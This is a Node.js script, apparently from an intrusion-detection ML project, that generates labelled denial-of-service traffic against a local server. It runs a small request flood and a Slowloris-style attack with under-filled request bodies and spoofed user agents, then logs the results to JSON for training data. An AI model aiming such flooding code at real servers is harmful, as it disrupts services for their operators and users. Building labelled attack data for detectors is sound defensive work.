const http = require("http");
const fs = require("fs");
const path = require("path");

const SERVER_HOST = "localhost";
const SERVER_PORT = 3000;
const LOG_DIR = "/Users/meenakshikumar/Desktop/machineLearning/ids_mlProject/logs";
const LOG_FILE = path.join(LOG_DIR, "attack_dos.json");

if (!fs.existsSync(LOG_DIR)) {
  fs.mkdirSync(LOG_DIR, { recursive: true });
}

function sendRequest(endpoint, method, payload, callback) {
  const data = payload ? JSON.stringify(payload) : null;
  const options = {
    hostname: SERVER_HOST,
    port: SERVER_PORT,
    path: endpoint,
    method: method,
    headers: {
      "Content-Type": "application/json",
      "Content-Length": data ? Buffer.byteLength(data) : 0,
      "User-Agent": "Python-urllib/3.9",
      "X-Request-Label": "attack",
      "X-Attack-Type": "dos"
    }
  };

  const req = http.request(options, (res) => {
    let body = "";
    res.on("data", (chunk) => { body += chunk; });
    res.on("end", () => callback(null, res.statusCode, body));
  });

  req.on("error", (err) => callback(err));
  
  if (data) {
    req.write(data);
  }
  req.end();
}

function generateRandomString(length) {
  const chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";
  let result = "";
  for (let i = 0; i < length; i++) {
    result += chars.charAt(Math.floor(Math.random() * chars.length));
  }
  return result;
}

function runFloodingAttack(count = 10, delay = 300) {
  const logs = [];
  const endpoints = ["/", "/login", "/search", "/data"];
  
  console.log(`Starting moderate DoS attack (${count} requests with ${delay}ms delay)...`);
  
  for (let i = 0; i < count; i++) {
    setTimeout(() => {
      const endpoint = endpoints[i % endpoints.length];
      const payload = { data: generateRandomString(20) };
      
      sendRequest(endpoint, "GET", payload, (err, statusCode, body) => {
        logs.push({
          timestamp: new Date().toISOString(),
          type: "dos_flood",
          endpoint: endpoint,
          method: "GET",
          payload_length: payload ? JSON.stringify(payload).length : 0,
          status: statusCode || "error",
          error: err ? err.message : null,
          request_number: i + 1
        });
        
        if (logs.length === count) {
          saveLogs(logs);
        }
      });
    }, i * delay);
  }
}

function runSlowLoris(count = 5, delay = 1000) {
  const logs = [];
  
  console.log(`Starting Slowloris attack (${count} slow connections)...`);
  
  for (let i = 0; i < count; i++) {
    setTimeout(() => {
      const data = JSON.stringify({ 
        partial: generateRandomString(20),
        conn_num: i + 1
      });
      
      const options = {
        hostname: SERVER_HOST,
        port: SERVER_PORT,
        path: "/data",
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "Content-Length": 1000,
          "User-Agent": "Mozilla/4.0",
          "X-Request-Label": "attack",
          "X-Attack-Type": "slowloris"
        }
      };
      
      const req = http.request(options, (res) => {
        let body = "";
        res.on("data", (chunk) => { body += chunk; });
        res.on("end", () => {
          logs.push({
            timestamp: new Date().toISOString(),
            type: "slowloris",
            endpoint: "/data",
            payload_length: data.length,
            status: res.statusCode || "error",
            request_number: i + 1
          });
          
          if (logs.length === count) {
            saveLogs(logs);
          }
        });
      });
      
      req.on("error", (err) => {
        logs.push({
          timestamp: new Date().toISOString(),
          type: "slowloris",
          endpoint: "/data",
          error: err.message,
          request_number: i + 1
        });
        
        if (logs.length === count) {
          saveLogs(logs);
        }
      });
      
      req.write(data);
      req.end();
    }, i * delay);
  }
}

function saveLogs(logs) {
  fs.writeFileSync(LOG_FILE, JSON.stringify(logs, null, 2));
  console.log(`DoS simulation complete. ${logs.length} requests logged.`);
}

runFloodingAttack(10, 300);
setTimeout(() => runSlowLoris(5, 800), 2000);
